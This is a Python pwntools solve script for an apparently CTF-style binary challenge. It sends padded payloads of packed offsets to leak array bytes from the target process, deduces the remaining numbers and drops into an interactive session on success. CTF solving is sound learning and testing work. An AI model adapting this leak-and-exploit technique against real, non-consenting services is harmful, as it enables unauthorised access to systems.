from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall"
context.binary = exe = ELF(_path, checksec=False)
def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sl(_data):
    chall.sendline(_data)

def check():
    chall.interactive()
    exit()

def read_idx(payloads):
    result = []
    for payload in payloads:
        chall.recv(timeout=1)
        sl(b'?')
        sl(payload[:-1])
        for i in range(14):
            result.append(int.from_bytes(chall.recv(1), 'little'))
    print(len(result))
    return result

def main():
    global chall
    while True:
        try:
            chall.recvuntil(b'100\n')
            arrsize = 0x150 # 1 byte only
            tmp = []
            result = []
            payload = b'0' * 0x64
            payload += b'\x00' * (0x80 - len(payload))
            for i in range(0, arrsize, 4):
                payload += p(0x81 + i + 0x38, 32)
                if 0x81 + i + 0x38 >= 465:
                    result.append(0x81 + i + 0x38)
                if(len(payload) == 0xb8):
                    tmp.append(payload)
                    payload = b'0' * 0x64
                    payload += b'\x00' * (0x80 - len(payload))
            if (len(payload) > 0x80):
                tmp.append(payload)
            print(len(tmp))
            result.extend(read_idx(tmp))
            guess = []
            for i in range(1, 101):
                if i not in result:
                    guess.append(i)
            result.append(guess[8])
            result.append(guess[0])
            payload = b''
            sl(b'!')
            for i in result:
                payload += str(i).encode() + b' '
            print(payload)
            print(guess)
            sl(payload[:-1])
            chall.recvuntil(b'Congratulations!')
            check()
        except Exception:
            chall.close()
            chall = conn()
            continue

if __name__ == "__main__":
    main()
